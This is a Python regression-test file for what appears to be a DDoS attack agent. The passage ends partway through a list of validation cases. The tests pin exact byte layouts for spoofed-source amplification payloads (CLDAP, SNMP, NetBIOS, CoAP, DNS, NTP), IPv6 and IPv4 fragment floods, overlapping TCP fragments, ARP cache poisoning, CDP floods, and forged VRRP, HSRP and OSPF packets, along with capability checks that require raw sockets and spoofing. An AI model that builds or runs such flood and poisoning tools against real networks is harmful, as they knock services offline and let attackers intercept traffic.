"""Focused regression tests for the embedded RainAI Python node agent."""
import os
import re
import sys
import unittest
import ipaddress
from unittest import mock

sys.path.insert(0, os.path.dirname(__file__))
import node_ddos_agent as agent  # noqa: E402


def ber(data):
    tag, length = data[0], data[1]
    off = 2
    if length & 0x80:
        n = length & 0x7f
        length = int.from_bytes(data[2:2 + n], "big")
        off += n
    return tag, data[off:off + length], data[off + length:]


def ber_int(data):
    tag, content, rest = ber(data)
    assert tag == 2
    return int.from_bytes(content, "big"), rest


class ReflectionProtocolTests(unittest.TestCase):
    def test_registry_matches_go(self):
        root = os.path.dirname(os.path.dirname(os.path.dirname(__file__)))
        with open(os.path.join(root, "internal", "ddos", "spec.go"), encoding="utf-8") as f:
            text = f.read()
        go_ids = sorted(re.findall(r'spec\("([a-z0-9_]+)"', text))
        self.assertEqual(go_ids, sorted(agent.METHODS))
        self.assertEqual(set(agent.METHODS), set(agent._METHOD_PARAM_SCHEMAS))
        self.assertEqual(len(agent.METHOD_SPECS), len(agent.METHODS))
        for meta in agent.METHOD_SPECS:
            self.assertEqual(meta["params_schema"], agent._METHOD_PARAM_SCHEMAS[meta["id"]])
        self.assertIn("http.keep_alive", agent._METHOD_PARAM_SCHEMAS["http_get"])

    def test_cldap_golden_vector(self):
        p = agent._build_amp_payload({"method": "cldap_amplification", "options": {}})
        self.assertEqual(p.hex(), "302d020101632804000a01020a0100020100020100010100a310040b6f626a656374436c61737304012a300304012a")
        custom = {"method": "cldap_amplification", "options": {"cldap": {"base_dn": "dc=example,dc=com", "scope": 1, "filter": "(cn=admin)", "attributes": ["cn", "mail"]}}}
        p = agent._build_amp_payload(custom)
        self.assertIn(b"dc=example,dc=com", p)
        self.assertIn(b"admin", p)
        self.assertIn(b"mail", p)
        agent._validate_amplification({"method": "cldap_amplification", "options": {}, "reflectors": ["198.51.100.1"], "spoof_source": "192.0.2.1"})

    def test_snmp_getbulk(self):
        p = agent._build_amp_payload({"method": "snmp_amplification", "options": {}})
        tag, msg, rest = ber(p)
        self.assertEqual((tag, rest), (0x30, b""))
        version, msg = ber_int(msg)
        self.assertEqual(version, 1)
        tag, community, msg = ber(msg)
        self.assertEqual((tag, community), (4, b"public"))
        tag, pdu, rest = ber(msg)
        self.assertEqual((tag, hex(tag), rest), (0xa5, "0xa5", b""))
        reqid, pdu = ber_int(pdu)
        self.assertTrue(0 <= reqid <= 0x7fffffff)
        nonrep, pdu = ber_int(pdu)
        maxrep, pdu = ber_int(pdu)
        self.assertEqual((nonrep, maxrep), (0, 50))
        tag, bindings, rest = ber(pdu)
        self.assertEqual((tag, rest), (0x30, b""))
        tag, vb, rest = ber(bindings)
        self.assertEqual((tag, rest), (0x30, b""))
        tag, oid, vb = ber(vb)
        self.assertEqual((tag, oid), (6, bytes.fromhex("2b06010201")))
        self.assertEqual(vb, b"\x05\x00")
        custom = {"snmp": {"community": "monitor", "max_repetitions": 100, "oids": ["1.3.6.1.4.1.9.9.46.1.3.1.1.4"]}}
        p = agent._build_amp_payload({"method": "snmp_amplification", "options": custom})
        self.assertIn(b"monitor", p)
        with self.assertRaises(ValueError):
            agent._build_amp_payload({"method": "snmp_amplification", "options": {"snmp": {"max_repetitions": 1001}}})

    def test_netbios_wildcard(self):
        p = agent._build_amp_payload({"method": "netbios_amplification", "options": {}})
        self.assertEqual(len(p), 50)
        self.assertEqual(p[2:12], bytes.fromhex("01100001000000000000"))
        self.assertEqual(p[12:46].hex(), "20434b" + "4141" * 15 + "00")
        self.assertEqual(p[46:], bytes.fromhex("00210001"))
        custom = {"netbios": {"name": "FILESRV", "suffix": 0x1b, "qtype": "NB"}}
        p = agent._build_amp_payload({"method": "netbios_amplification", "options": custom})
        self.assertTrue(p.endswith(bytes.fromhex("00200001")))
        raw = bytearray()
        for i in range(16):
            raw.append(((p[13 + i * 2] - 65) << 4) | (p[14 + i * 2] - 65))
        self.assertEqual(bytes(raw), b"FILESRV" + b"\x00" * 8 + b"\x1b")
        with self.assertRaises(ValueError):
            agent._build_amp_payload({"method": "netbios_amplification", "options": {"netbios": {"name": "1234567890123456"}}})

    def test_coap(self):
        p = agent._build_amp_payload({"method": "coap_amplification", "options": {}})
        self.assertEqual(len(p), 21)
        self.assertEqual(p[:2], b"\x40\x01")
        self.assertEqual(p[4:], bytes.fromhex("bb2e77656c6c2d6b6e6f776e04636f7265"))
        p = agent._build_amp_payload({"method": "coap_amplification", "options": {"coap": {"uri": "/abcdefghijklmnop"}}})
        self.assertEqual(p[4:], b"\xbd\x03abcdefghijklmnop")
        p = agent._build_amp_payload({"method": "coap_amplification", "options": {"coap": {"method": "POST", "confirmable": False, "uri": "/a?x=1", "payload": "hi"}}})
        self.assertEqual(p[:2], b"\x50\x02")
        self.assertTrue(p.endswith(b"\xffhi"))
        with self.assertRaises(ValueError):
            agent._build_amp_payload({"method": "coap_amplification", "options": {"coap": {"uri": "relative"}}})


class IPv6FullTests(unittest.TestCase):
    SRC = ipaddress.IPv6Address("2001:db8::2").packed
    DST = ipaddress.IPv6Address("2001:db8::1").packed

    def test_fragment_set_reassembly(self):
        j = {"method": "ipv6_fragment_flood", "target": "[2001:db8::1]:443", "options": {"ipv6": {
            "fragment_size": 64, "fragment_count": 3, "hop_limit": 55, "source": "2001:db8::2"}}}
        cfg = agent._ipv6_full_config(j)
        frames = agent._build_ipv6_fragment_set(self.SRC, self.DST, 40000, 443, cfg)
        self.assertEqual(len(frames), 3)
        ident = frames[0][44:48]
        assembled = bytearray()
        for i, frame in enumerate(frames):
            self.assertEqual(len(frame), 112)
            self.assertEqual(frame[0] >> 4, 6)
            self.assertEqual(frame[6:8], bytes([44, 55]))
            self.assertEqual(int.from_bytes(frame[4:6], "big"), 72)
            self.assertEqual(frame[8:24], self.SRC)
            self.assertEqual(frame[24:40], self.DST)
            self.assertEqual(frame[40:42], bytes([17, 0]))
            self.assertEqual(frame[44:48], ident)
            field = int.from_bytes(frame[42:44], "big")
            self.assertEqual(field >> 3, i * 64 // 8)
            self.assertEqual(field & 1, 1 if i < 2 else 0)
            assembled += frame[48:]
        self.assertEqual(len(assembled), 192)
        self.assertEqual(assembled[:6].hex(), "9c4001bb00c0")
        self.assertEqual(assembled[8:], b"x" * 184)
        zero = bytearray(assembled); zero[6:8] = b"\x00\x00"
        self.assertEqual(agent._ipv6_upper_checksum(self.SRC, self.DST, bytes(zero), 17), int.from_bytes(assembled[6:8], "big"))
        cfg["frag_count"] = 1
        atomic = agent._build_ipv6_fragment_set(self.SRC, self.DST, 40000, 443, cfg)
        self.assertEqual(len(atomic), 1)
        self.assertEqual(atomic[0][42:44], b"\x00\x00")

    def test_extension_chain(self):
        j = {"method": "ipv6_extension_header_flood", "target": "[2001:db8::1]:443", "options": {"ipv6": {
            "header_count": 5, "header_types": ["hop", "destination", "routing", "destination", "destination"],
            "payload_size": 16, "hop_limit": 42, "source": "2001:db8::2"}}}
        cfg = agent._ipv6_full_config(j)
        self.assertEqual(cfg["headers"], [0, 60, 43, 60, 60])
        frame = agent._build_ipv6_extension_chain(self.SRC, self.DST, 40000, 443, cfg)
        self.assertEqual(len(frame), 104)
        self.assertEqual((frame[0] >> 4, frame[6], frame[7]), (6, 0, 42))
        self.assertEqual(int.from_bytes(frame[4:6], "big"), 64)
        off = 40
        for i, typ in enumerate(cfg["headers"]):
            expected_next = cfg["headers"][i + 1] if i + 1 < len(cfg["headers"]) else 17
            self.assertEqual(frame[off:off + 2], bytes([expected_next, 0]))
            off += 8
        udp = frame[off:]
        self.assertEqual(len(udp), 24)
        self.assertEqual(udp[:6].hex(), "9c4001bb0018")
        self.assertEqual(udp[8:], b"x" * 16)
        zero = bytearray(udp); zero[6:8] = b"\x00\x00"
        self.assertEqual(agent._ipv6_upper_checksum(self.SRC, self.DST, bytes(zero), 17), int.from_bytes(udp[6:8], "big"))
        j["options"]["ipv6"] = {"header_count": 3, "header_types": ["hop", "destination", "fragment"], "payload_size": 8, "source": "2001:db8::2"}
        cfg = agent._ipv6_full_config(j)
        frame = agent._build_ipv6_extension_chain(self.SRC, self.DST, 40000, 443, cfg)
        self.assertEqual((len(frame), frame[40 + 2 * 8:40 + 2 * 8 + 4]), (80, bytes([17, 0, 0, 0])))
        self.assertEqual(agent._ipv6_header_sequence(1, []), [60])
        self.assertEqual(agent._ipv6_header_sequence(4, []), [0, 60, 60, 60])
        self.assertEqual(agent._ipv6_header_sequence(4, ["destination", "routing"]), [60, 43, 60, 43])

    def test_validation_and_capability(self):
        valid = {"method": "ipv6_fragment_flood", "target": "[2001:db8::1]:9", "options": {"ipv6": {"fragment_size": 1280, "fragment_count": 2}}}
        agent._validate_ipv6(valid)
        bad = [
            {"method": "ipv6_fragment_flood", "target": "192.0.2.1:9", "options": {}},
            {"method": "ipv6_fragment_flood", "target": "[2001:db8::1]:9", "options": {"ipv6": {"fragment_size": 1001}}},
            {"method": "ipv6_fragment_flood", "target": "[2001:db8::1]:9", "options": {"ipv6": {"fragment_size": 1400, "fragment_count": 64}}},
            {"method": "ipv6_extension_header_flood", "target": "[2001:db8::1]:9", "options": {"ipv6": {"header_count": 2, "header_types": ["hop", "hop"]}}},
            {"method": "ipv6_extension_header_flood", "target": "[2001:db8::1]:9", "options": {"ipv6": {"header_count": 2, "header_types": ["fragment", "destination"]}}},
            {"method": "ipv6_extension_header_flood", "target": "[2001:db8::1]:9", "options": {"ipv6": {"source": "192.0.2.1"}}},
        ]
        for item in bad:
            with self.assertRaises(ValueError):
                agent._validate_ipv6(item)
        row = agent.META["ipv6_fragment_flood"]
        self.assertFalse(agent._method_available(row, {"ipv6_raw": True, "ipv6_raw_hdrincl": False}))
        self.assertTrue(agent._method_available(row, {"ipv6_raw": True, "ipv6_raw_hdrincl": True}))


class ReflectionMultiTests(unittest.TestCase):
    @staticmethod
    def valid():
        return {
            "method": "reflection_multi", "target": "192.0.2.10:80",
            "reflectors": ["198.51.100.1:53", "udp://198.51.100.2:123", "198.51.100.1:53"],
            "spoof_source": "192.0.2.10",
            "vectors": [
                {"method": "dns_amplification", "weight": 2, "options": {"dns": {"qname": "mix.example"}}},
                {"method": "NTP_AMPLIFICATION", "weight": 0, "options": {"ntp": {"mode": "readvar"}}},
                {"method": "coap_amplification", "weight": -1, "options": {"coap": {"uri": "/.well-known/core"}}},
            ],
        }

    def test_pick_weights(self):
        vectors = [{"method": "a", "weight": 2}, {"method": "b", "weight": 1}, {"method": "c", "weight": 0}]
        want = ["a", "a", "b", "c", "a", "a", "b", "c"]
        for attempt, expected in enumerate(want):
            got, weight = agent._pick_reflection_vector(vectors, attempt)
            self.assertEqual(got["method"], expected)
            self.assertEqual(weight, 2 if expected == "a" else 1)
        self.assertEqual(agent._pick_reflection_vector(vectors, -1)[0]["method"], "a")
        with self.assertRaises(ValueError):
            agent._pick_reflection_vector([], 0)
        with self.assertRaises(ValueError):
            agent._pick_reflection_vector([{"method": "a", "weight": 1000001}], 0)

    def test_validation(self):
        req = self.valid()
        agent._validate_reflection_multi(req)
        self.assertEqual(req["reflectors"], ["198.51.100.1:53", "198.51.100.2:123"])
        self.assertEqual([v["weight"] for v in req["vectors"]], [2, 1, 1])
        self.assertEqual([v["method"] for v in req["vectors"]], ["dns_amplification", "ntp_amplification", "coap_amplification"])
        self.assertEqual(req["vectors"][0]["options"]["dns"]["qname"], "mix.example")
        bad = []
        def case(fn):
            r = self.valid(); fn(r); bad.append(r)
        case(lambda r: r.update(reflectors=[]))
        case(lambda r: r.update(reflectors=["198.51.100.1"]))
        case(lambda r: r.update(reflectors=["udp://198.51.100.1"]))
        case(lambda r: r.update(reflectors=["198.51.100.1:99999"]))
        case(lambda r: r.update(vectors=[]))
        case(lambda r: r.update(vectors=[{"method": "dns_query_flood"}]))
        case(lambda r: r.update(vectors=[{"method": "reflection_multi"}]))
        case(lambda r: r.update(vectors=[{"method": "coap_amplification", "options": {"coap": {"method": "PATCH"}}}]))
        case(lambda r: r["vectors"][0].update(weight=1000001))
        case(lambda r: r.update(spoof_source=""))
        case(lambda r: r.update(spoof_source="not-an-ip"))
        case(lambda r: r.update(spoof_range="0.0.0.0/0"))
        case(lambda r: r.update(vectors=[{"method": "dns_amplification"} for _ in range(33)]))
        for i, item in enumerate(bad):
            with self.subTest(i=i), self.assertRaises(ValueError):
                agent._validate_reflection_multi(item)
        rng = self.valid(); rng["spoof_source"] = ""; rng["spoof_range"] = "192.0.2.0/24"
        agent._validate_reflection_multi(rng)
        self.assertEqual(rng["spoof_range"], "192.0.2.0/24")

    def test_capability(self):
        row = agent.META["reflection_multi"]
        self.assertEqual((row[2], row[3], row[4]), ("mixed", "host_port", "packets"))
        for caps in ({"raw_socket": False, "can_spoof_source": False},
                     {"raw_socket": True, "can_spoof_source": False},
                     {"raw_socket": False, "can_spoof_source": True}):
            self.assertFalse(agent._method_available(row, caps))
        self.assertTrue(agent._method_available(row, {"raw_socket": True, "can_spoof_source": True}))

    def test_one_terminal_accounting(self):
        req = self.valid()
        agent._validate_reflection_multi(req)
        j = dict(req, sent=0, ok=0, err=0, bytes=0, packets=0)
        with mock.patch.object(agent, "_send_amplification", return_value=57) as send:
            agent._one(j, b"")
        send.assert_called_once()
        self.assertEqual((j["sent"], j["ok"], j["err"], j["packets"], j["bytes"]), (1, 1, 0, 1, 57))

    def test_other_terminal_branch_accounting(self):
        cases = [
            ("dns_amplification", "_send_amplification", 57, 1, 57),
            ("arp_flood", "_send_l2", 60, 1, 60),
            ("ipv6_fragment_flood", "_send_ipv6_full", (3, 336), 3, 336),
            ("icmp_fragment", "_send_ipv4_fragments", (3, 252), 3, 252),
        ]
        for method, target, result, packets, total in cases:
            j = {"method": method, "target": "192.0.2.1:80", "sent": 0, "ok": 0, "err": 0, "bytes": 0, "packets": 0}
            with self.subTest(method=method), mock.patch.object(agent, target, return_value=result):
                agent._one(j, b"")
            self.assertEqual((j["sent"], j["ok"], j["err"], j["packets"], j["bytes"]), (1, 1, 0, packets, total))


class L2ControlTests(unittest.TestCase):
    def test_cdp_frame(self):
        src = bytes.fromhex("020000000077")
        frame = agent._build_cdp_frame(src, "Switch-Node", "GigabitEthernet1/0/9", "RainCough CDP 1.0", "Linux", 180, 8)
        self.assertGreater(len(frame), 60)
        self.assertEqual(frame[:6], bytes.fromhex("01000ccccccc"))
        self.assertEqual(frame[6:12], src)
        self.assertEqual(int.from_bytes(frame[12:14], "big"), len(frame) - 14)
        self.assertEqual(frame[14:22], bytes.fromhex("aaaa0300000c2000"))
        cdp = frame[22:]
        self.assertEqual(cdp[:2], bytes([2, 180]))
        self.assertEqual(agent._icmp_checksum(cdp), 0)
        tlvs = {}
        off = 4
        while off < len(cdp):
            typ = int.from_bytes(cdp[off:off + 2], "big")
            length = int.from_bytes(cdp[off + 2:off + 4], "big")
            self.assertGreaterEqual(length, 4)
            tlvs[typ] = cdp[off + 4:off + length]
            off += length
        self.assertEqual(off, len(cdp))
        self.assertEqual(tlvs[1], b"Switch-Node")
        self.assertEqual(tlvs[3], b"GigabitEthernet1/0/9")
        self.assertEqual(tlvs[4], b"\x00\x00\x00\x08")
        self.assertEqual(tlvs[5], b"RainCough CDP 1.0")
        self.assertEqual(tlvs[6], b"Linux")
        with self.assertRaises(ValueError):
            agent._build_cdp_frame(src, "", "p1", "v", "p", 180, 8)
        with self.assertRaises(ValueError):
            agent._build_cdp_frame(src, "d", "p1", "v", "p", 0, 8)

    def test_arp_cache_poison_frame_and_validation(self):
        j = {"method": "arp_cache_poison", "target": "192.0.2.50:9", "options": {
            "l2": {"interface": "eth0", "src_mac": "02:00:00:00:00:99", "dst_mac": "02:00:00:00:00:50"},
            "arp": {"gateway_ip": "192.0.2.1", "spoof_mac": "02:00:00:00:00:99"},
        }}
        agent._validate_l2(j)
        frame = agent._build_l2_frame(j, "eth0")
        self.assertEqual(len(frame), 60)
        self.assertEqual(frame[:6], bytes.fromhex("020000000050"))
        self.assertEqual(frame[6:12], bytes.fromhex("020000000099"))
        self.assertEqual(frame[12:14], b"\x08\x06")
        arp = frame[14:42]
        self.assertEqual(arp[6:8], b"\x00\x02")
        self.assertEqual(arp[8:14], bytes.fromhex("020000000099"))
        self.assertEqual(arp[14:18], bytes.fromhex("c0000201"))
        self.assertEqual(arp[18:24], bytes.fromhex("020000000050"))
        self.assertEqual(arp[24:28], bytes.fromhex("c0000232"))
        # victim_ip override and validation failures
        j["options"]["arp"]["victim_ip"] = "192.0.2.60"
        agent._validate_l2(j)
        self.assertEqual(agent._build_l2_frame(j, "eth0")[14 + 24:14 + 28], bytes.fromhex("c000023c"))
        bad = []
        def case(fn):
            item = {"method": "arp_cache_poison", "target": "192.0.2.50:9", "options": {
                "l2": {"interface": "eth0", "src_mac": "02:00:00:00:00:99", "dst_mac": "02:00:00:00:00:50"},
                "arp": {"gateway_ip": "192.0.2.1", "spoof_mac": "02:00:00:00:00:99"}}}
            fn(item["options"]); bad.append(item)
        case(lambda o: o["arp"].pop("gateway_ip"))
        case(lambda o: o["arp"].update(gateway_ip="192.0.2.50"))
        case(lambda o: o["arp"].update(victim_ip="bad"))
        case(lambda o: o["arp"].update(victim_ip="192.0.2.1"))
        case(lambda o: o["l2"].pop("dst_mac"))
        case(lambda o: o["arp"].update(spoof_mac="bad-mac"))
        case(lambda o: o["l2"].update(dst_mac="bad-mac"))
        for i, item in enumerate(bad):
            with self.subTest(i=i), self.assertRaises((ValueError, TypeError)):
                agent._validate_l2(item)

    def test_cdp_validation(self):
        valid = {"method": "cdp_flood", "target": "192.0.2.50:9", "options": {
            "l2": {"interface": "eth0", "src_mac": "02:00:00:00:00:77"},
            "cdp": {"ttl": 60, "capabilities": 16, "device_id": "test-switch"}}}
        agent._validate_l2(valid)
        for cdp in ({"ttl": 0}, {"ttl": 256}, {"capabilities": -1}, {"capabilities": 4294967296}, {"device_id": "x" * 256}):
            item = {"method": "cdp_flood", "target": "192.0.2.50:9", "options": {"l2": {"interface": "eth0"}, "cdp": cdp}}
            with self.subTest(cdp=cdp), self.assertRaises(ValueError):
                agent._validate_l2(item)
        for method in ("arp_cache_poison", "cdp_flood"):
            row = agent.META[method]
            self.assertEqual((row[2], row[3], row[4]), ("l2", "host_port", "packets"))
            self.assertTrue(agent._method_available(row, {"raw_socket": True, "l2_access": True}))
            self.assertFalse(agent._method_available(row, {"raw_socket": True, "l2_access": False}))


class RoutingControlTests(unittest.TestCase):
    @staticmethod
    def ipv4(text): return ipaddress.IPv4Address(text).packed

    def test_vrrp_golden_and_checksum(self):
        eth_src = agent._vrrp_virtual_mac(7)
        frame, v = agent._build_vrrp_frame(eth_src, self.ipv4("192.0.2.10"), 7, 120, 1,
                                           [self.ipv4("192.0.2.1"), self.ipv4("192.0.2.2")], "")
        self.assertEqual(v.hex(), "210778020001e2f0c0000201c00002020000000000000000")
        self.assertEqual(len(frame), 60)
        self.assertEqual(frame[:6], bytes.fromhex("00005e000107"))
        self.assertEqual(frame[6:12], eth_src)
        ip = frame[14:34]
        self.assertEqual((ip[0], ip[8], ip[9]), (0x45, 255, 112))
        self.assertEqual(int.from_bytes(ip[2:4], "big"), 44)
        self.assertEqual(ip[12:16], self.ipv4("192.0.2.10"))
        self.assertEqual(ip[16:20], bytes([224, 0, 0, 18]))
        self.assertEqual(agent._icmp_checksum(ip), 0)
        frame, v = agent._build_vrrp_frame(eth_src, self.ipv4("192.0.2.10"), 7, 120, 1, [self.ipv4("192.0.2.1")], "secret")
        self.assertEqual(v.hex(), "21077801010167a8c00002017365637265740000")
        self.assertEqual(agent._icmp_checksum(v), 0)

    def test_hsrp_golden_and_checksum(self):
        eth_src = bytes.fromhex("020000000044"); src = self.ipv4("192.0.2.20"); vip = self.ipv4("192.0.2.1")
        frame, h = agent._build_hsrp_frame(eth_src, src, vip, 5, 0, 16, 3, 10, 110, "cisco")
        self.assertEqual(h.hex(), "000010030a6e0500636973636f000000c0000201")
        self.assertEqual(len(frame), 62)
        self.assertEqual(frame[:6], bytes.fromhex("00000c07ac05"))
        ip = frame[14:34]
        self.assertEqual((ip[8], ip[9]), (1, 17)); self.assertEqual(agent._icmp_checksum(ip), 0)
        udp = frame[34:42]; payload = frame[42:]
        self.assertEqual(int.from_bytes(udp[0:2], "big"), 1985); self.assertEqual(int.from_bytes(udp[2:4], "big"), 1985)
        pseudo = ip[12:16] + ip[16:20] + b"\x00\x11" + len(udp + payload).to_bytes(2, "big") + udp + payload
        self.assertEqual(agent._icmp_checksum(pseudo), 0)

    def test_ospf_hello_and_checksum(self):
        eth_src = bytes.fromhex("020000000055"); src = self.ipv4("192.0.2.30")
        router = self.ipv4("1.1.1.1"); area = self.ipv4("0.0.0.1"); mask = self.ipv4("255.255.255.0")
        dr = self.ipv4("192.0.2.1"); bdr = self.ipv4("192.0.2.2")
        neighbors = [self.ipv4("192.0.2.3"), self.ipv4("192.0.2.4")]
        frame, h = agent._build_ospf_hello_frame(eth_src, src, router, area, mask, dr, bdr, 10, 40, 1, neighbors)
        self.assertEqual(len(frame), 86); self.assertEqual(len(h), 52)
        self.assertEqual(frame[:6], bytes.fromhex("01005e000005")); self.assertEqual(frame[6:12], eth_src)
        ip = frame[14:34]
        self.assertEqual((ip[8], ip[9]), (1, 89)); self.assertEqual(ip[16:20], bytes([224, 0, 0, 5])); self.assertEqual(agent._icmp_checksum(ip), 0)
        self.assertEqual(h[:4], bytes([2, 1, 0, 52])); self.assertEqual(agent._icmp_checksum(h), 0)
        self.assertEqual((h[4:8], h[8:12], h[24:28]), (router, area, mask))
        self.assertEqual(int.from_bytes(h[28:30], "big"), 10); self.assertEqual((h[30], h[31]), (2, 1))
        self.assertEqual(int.from_bytes(h[32:36], "big"), 40); self.assertEqual((h[36:40], h[40:44], h[44:48], h[48:52]), (dr, bdr, neighbors[0], neighbors[1]))

    def test_validation_and_dispatch(self):
        vrrp = {"method": "vrrp_hsrp_flood", "target": "192.0.2.50:9", "options": {
            "l2": {"interface": "eth0", "src_mac": "02:00:00:00:00:44"},
            "vrrp": {"vrid": 7, "priority": 120, "auth": "secret", "addrs": ["192.0.2.1", "192.0.2.2"], "source_ip": "192.0.2.10"}}}
        agent._validate_l2(vrrp)
        frame = agent._build_l2_frame(vrrp, "eth0")
        self.assertEqual(frame[:6], bytes.fromhex("00005e000107")); self.assertEqual(frame[14 + 8], 255); self.assertEqual(frame[14 + 9], 112)
        hsrp = {"method": "vrrp_hsrp_flood", "target": "192.0.2.50:9", "options": {
            "l2": {"interface": "eth0", "src_mac": "02:00:00:00:00:44"}, "vrrp_hsrp": {"protocol": "hsrp"},
            "hsrp": {"group": 5, "virtual_ip": "192.0.2.1", "source_ip": "192.0.2.20"}}}
        agent._validate_l2(hsrp)
        frame = agent._build_l2_frame(hsrp, "eth0")
        self.assertEqual(frame[:6], bytes.fromhex("00000c07ac05")); self.assertEqual(frame[14 + 8], 1)
        ospf = {"method": "ospf_hello_flood", "target": "192.0.2.50:9", "options": {
            "l2": {"interface": "eth0", "src_mac": "02:00:00:00:00:55"},
            "ospf": {"router_id": "1.1.1.1", "area_id": "0.0.0.1", "network_mask": "255.255.255.0", "source_ip": "192.0.2.30", "neighbors": ["192.0.2.3"]}}}
        agent._validate_l2(ospf)
        frame = agent._build_l2_frame(ospf, "eth0")
        self.assertEqual(frame[:6], bytes.fromhex("01005e000005")); self.assertEqual(frame[14 + 9], 89); self.assertEqual(frame[14 + 8], 1)
        bad_vrrp = [
            {"vrrp_hsrp": {"protocol": "bogus"}}, {"vrrp": {"vrid": 0}}, {"vrrp": {"priority": 256}},
            {"vrrp": {"interval": 0}}, {"vrrp": {"auth": "123456789"}}, {"vrrp": {"addrs": ["2001:db8::1"]}},
            {"vrrp": {"source_ip": "bad"}},
        ]
        for extra in bad_vrrp:
            item = {"method": "vrrp_hsrp_flood", "target": "192.0.2.50:9", "options": {"l2": {"interface": "eth0"}, **extra}}
            with self.subTest(extra=extra), self.assertRaises(ValueError):
                agent._validate_l2(item)
        bad_hsrp = [{}, {"virtual_ip": "192.0.2.1", "group": 0}, {"virtual_ip": "192.0.2.1", "state": 3}, {"virtual_ip": "192.0.2.1", "auth": "123456789"}]
        for hsrp_opts in bad_hsrp:
            item = {"method": "vrrp_hsrp_flood", "target": "192.0.2.50:9", "options": {"l2": {"interface": "eth0"}, "vrrp_hsrp": {"protocol": "hsrp"}, "hsrp": hsrp_opts}}
            with self.subTest(hsrp=hsrp_opts), self.assertRaises(ValueError):
                agent._validate_l2(item)
        bad_ospf = [{"network_mask": "not-a-mask"}, {"hello_interval": 0}, {"dead_interval": 65536}, {"router_priority": 256}, {"neighbors": ["2001:db8::1"]}]
        for ospf_opts in bad_ospf:
            item = {"method": "ospf_hello_flood", "target": "192.0.2.50:9", "options": {"l2": {"interface": "eth0"}, "ospf": ospf_opts}}
            with self.subTest(ospf=ospf_opts), self.assertRaises(ValueError):
                agent._validate_l2(item)
        for method in ("vrrp_hsrp_flood", "ospf_hello_flood"):
            row = agent.META[method]
            self.assertEqual((row[2], row[3], row[4]), ("l2", "host_port", "packets"))
            self.assertTrue(agent._method_available(row, {"raw_socket": True, "l2_access": True}))


class IPv4FragmentTests(unittest.TestCase):
    SRC = ipaddress.IPv4Address("192.0.2.20").packed
    DST = ipaddress.IPv4Address("192.0.2.10").packed

    def test_udp_fragments_and_reassembly(self):
        full = agent._build_ipv4_udp(self.SRC, self.DST, 40000, 5000, b"x" * 184, 0x1234)
        frames = agent._build_ipv4_fragment_set(self.SRC, self.DST, 60, 17, 0x1234, full[20:], 64)
        self.assertEqual(len(frames), 3)
        assembled = bytearray()
        for i, frame in enumerate(frames):
            self.assertEqual(len(frame), 84); self.assertEqual(frame[0], 0x45)
            self.assertEqual(int.from_bytes(frame[2:4], "big"), 84); self.assertEqual(int.from_bytes(frame[4:6], "big"), 0x1234)
            self.assertEqual((frame[8], frame[9]), (60, 17)); self.assertEqual(frame[12:16], self.SRC); self.assertEqual(frame[16:20], self.DST)
            self.assertEqual(agent._icmp_checksum(frame[:20]), 0)
            field = int.from_bytes(frame[6:8], "big")
            self.assertEqual(field & 0x1fff, i * 8); self.assertEqual(bool(field & 0x2000), i < 2)
            assembled += frame[20:]
        self.assertEqual(bytes(assembled), full[20:]); self.assertEqual(assembled[:6].hex(), "9c40138800c0")
        self.assertEqual(assembled[8:], b"x" * 184)
        one = agent._build_ipv4_fragment_set(self.SRC, self.DST, 60, 17, 0x1234, bytes(assembled[:64]), 64)
        self.assertEqual(len(one), 1); self.assertEqual(one[0][6:8], b"\x00\x00")

    def test_overlapping_tcp_fragments(self):
        seg = agent._build_ipv4_tcp_segment(self.SRC, self.DST, 12345, 443, 232)
        self.assertEqual(len(seg), 232); self.assertEqual(int.from_bytes(seg[:2], "big"), 12345); self.assertEqual(int.from_bytes(seg[2:4], "big"), 443)
        self.assertEqual((seg[12], seg[13]), (0x50, 0x02)); zero = bytearray(seg); zero[16:18] = b"\x00\x00"
        pseudo = self.SRC + self.DST + b"\x00\x06" + len(seg).to_bytes(2, "big")
        self.assertEqual(int.from_bytes(seg[16:18], "big"), agent._icmp_checksum(pseudo + bytes(zero)))
        frames = agent._build_ipv4_overlapping_fragments(self.SRC, self.DST, 50, 6, 0x2222, seg, 64, 8, 4)
        self.assertEqual([int.from_bytes(f[6:8], "big") for f in frames], [0x2000, 0x2007, 0x200e, 0x0015])
        reassembled = bytearray(len(seg)); written = [False] * len(seg)
        for frame in frames:
            self.assertEqual(len(frame), 84); self.assertEqual(frame[9], 6)
            off = int.from_bytes(frame[6:8], "big") & 0x1fff; off *= 8; chunk = frame[20:]
            reassembled[off:off + len(chunk)] = chunk
            for j in range(len(chunk)): written[off + j] = True
        self.assertTrue(all(written)); self.assertEqual(bytes(reassembled), seg)
        with self.assertRaises(ValueError):
            agent._build_ipv4_overlapping_fragments(self.SRC, self.DST, 64, 6, 1, seg, 64, 0, 4)

    def test_icmp_fragment_and_validation(self):
        icmp = bytearray(192); icmp[0] = 8; icmp[4:8] = bytes.fromhex("12340001"); icmp[8:] = b"x" * 184
        icmp[2:4] = agent._icmp_checksum(bytes(icmp)).to_bytes(2, "big")
        frames = agent._build_ipv4_fragment_set(self.SRC, self.DST, 44, 1, 0x3333, bytes(icmp), 64)
        self.assertEqual(len(frames), 3); self.assertTrue(all(f[9] == 1 and f[8] == 44 for f in frames))
        joined = b"".join(f[20:] for f in frames); self.assertEqual(joined, bytes(icmp)); self.assertEqual(agent._icmp_checksum(joined), 0)
        valid = [
            {"method": "ip_fragment_flood", "target": "192.0.2.10:5000", "options": {"ipv4": {"fragment_size": 64, "fragment_count": 3, "source": "192.0.2.20"}}},
            {"method": "tcp_frag_overlap", "target": "192.0.2.10:5000", "options": {"ipv4": {"fragment_size": 64, "overlap_bytes": 8, "fragment_count": 4, "source": "192.0.2.20"}}},
            {"method": "icmp_fragment", "target": "192.0.2.10:5000", "options": {"ipv4": {"fragment_size": 64, "fragment_count": 3, "source": "192.0.2.20"}}},
        ]
        for item in valid: agent._validate_ipv4_frag(item)
        bad = [
            {"method": "ip_fragment_flood", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_size": 1001}}},
            {"method": "ip_fragment_flood", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_size": 1482}}},
            {"method": "ip_fragment_flood", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_count": 0}}},
            {"method": "ip_fragment_flood", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_size": 1280, "fragment_count": 64}}},
            {"method": "ip_fragment_flood", "target": "192.0.2.10:9", "options": {"ipv4": {"ttl": 0}}},
            {"method": "ip_fragment_flood", "target": "192.0.2.10:9", "options": {"ipv4": {"source": "2001:db8::1"}}},
            {"method": "tcp_frag_overlap", "target": "192.0.2.10:9", "options": {"ipv4": {"overlap_bytes": 0}}},
